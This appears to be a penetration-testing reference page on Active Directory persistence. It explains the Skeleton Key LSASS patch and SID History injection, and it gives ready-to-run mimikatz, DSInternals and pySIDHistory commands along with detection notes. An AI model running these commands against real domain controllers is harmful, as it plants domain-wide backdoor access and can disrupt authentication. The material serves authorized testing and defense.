# AD Persistence — Skeleton Key & SID History

## Skeleton Key

**Theory**: Skeleton Key patches `lsass.exe` in memory on a DC to accept a chosen master
password for *any* domain account in addition to its real one. Needs
DA (`SeDebugPrivilege`); being a pure in-memory patch it does **not survive a DC reboot**.

- NTLM: hooks `MsvpSamValidate()` (in `MSV1_0.dll`) to fall back to the master password's hash
  when the real password fails (legitimate logons keep working).
- Kerberos: RC4-HMAC only (its KDF has no per-user salt, so one skeleton RC4 key works for every
  account; AES would need per-user keys). `SamIRetrieveMultiplePrimaryCredentials()` is hooked
  to force RC4 negotiation, and `CDLocateCSystem()`'s `Decrypt` in `cryptdll.dll` falls back to
  the skeleton RC4 key on real-password failure.

**Practice** (mimikatz, up to Windows Server 2019 64-bit):

```
mimikatz "privilege::debug" "misc::skeleton"
```

Default master password is `mimikatz`. Any domain account then
authenticates with either its real password or `mimikatz`, over NTLM or
RC4-Kerberos, network-wide.

*Applicability*: the Kerberos half depends on RC4 being allowed for the target
accounts; where DCs default to AES-SHA1 (2026 updates, see `references/credential-access.md`
OverPass-the-Hash) or accounts are AES-only, Kerberos use of the skeleton key can fail
while the NTLM half still works. Check `msDS-SupportedEncryptionTypes`/domain policy first
and read a Kerberos failure as environment, not tool failure.

**Reporting/detection notes**: dies on reboot. Live detection is awkward (memory patch, not a
log event); practical signals are LSASS integrity (PPL/Credential Guard block the injection
primitive) and RC4-Kerberos usage from accounts/hosts that normally negotiate AES (see the
AS-REP/Kerberoasting RC4-downgrade material in `references/kerberos.md`).

## SID History

**Theory**: `sIDHistory` legitimately lets an object keep access across a domain migration —
Windows honors both SIDs when building the access token. Injecting a privileged SID (Domain
Admins RID 512, Enterprise Admins RID 519) into a controlled account's `sIDHistory` grants that
access without group membership — visible only in the less-audited `sIDHistory` attribute.

**Practice**:

```powershell
# Pre-Windows Server 2016 DCs — mimikatz (broken on 2016+, see below)
mimikatz "privilege::debug" "sid::patch" "sid::add /sam:AttackerUser /new:Builtin\administrators"
mimikatz "sid::lookup /name:InterestingUser"   # resolve an arbitrary SID first if needed

# Windows Server 2016+ DCs — DSInternals (also works pre-2016);
# stops and restarts NTDS on the DC, so plan for a brief auth outage.
# Operator-provisioned: needs DSInternals with Add-ADDBSidHistory exported (excluded by default
# since 4.15) already on the DC — check `Get-Command Add-ADDBSidHistory`; absent → hand back the
# prerequisite, never install or patch the module on a client DC yourself
Stop-service NTDS -force
Add-ADDBSidHistory -samaccountname AttackerUser -sidhistory $SIDOfInterestingUser -DBPath C:\Windows\ntds\ntds.dit -Force
Start-service NTDS
```

```bash
# UNIX-like — pySIDHistory (not in the image: operator-provisioned; its main.py below), two methods
# DSInternals-equivalent: offline ntds.dit edit, works same-domain, any RID, but stops/restarts NTDS (~5-10s outage) -- do not run against production DCs
python3 main.py -d $DOMAIN -u $USER -p $PASSWORD --dc-ip $DC_IP --target $TARGET_USER --inject domain-admins --force

# DRSUAPI (DRSAddSidHistory, opnum 20): no disk writes, no NTDS downtime, stealthier —
# but SID filtering at forest trust boundaries limits it to RID > 1000
python3 main.py -d $DOMAIN -u $USER -p $PASSWORD --dc-ip $DC_IP --method drsuapi \
    --target $TARGET_USER --source-user $SRC_USER --source-domain $SRC_DOMAIN \
    --src-username $SRC_USER --src-password $SRC_PASSWORD --src-domain $SRC_DOMAIN
```

Cross-domain/cross-forest SID History abuse for trust-boundary escalation
(targeting `Enterprise Admins` across a forest trust, SID filtering bypass
considerations) is covered in full under `references/trusts-sid.md`.

**Reporting/detection notes**: `sIDHistory` should be empty for the vast
majority of accounts outside an active migration project — any populated
value, and especially any value resolving to a RID under 1000 (built-in/
well-known privileged groups), is a high-confidence finding on its own.

```powershell
Get-ADUser -Filter * -Properties SIDHistory | Where-Object { $_.SIDHistory -ne $null }
```
Also correlate DC-local NTDS service stop/start events (7036) with the
DSInternals method's outage window, and flag any `DRSAddSidHistory` RPC
call sourced from a non-DC host for the DRSUAPI method.
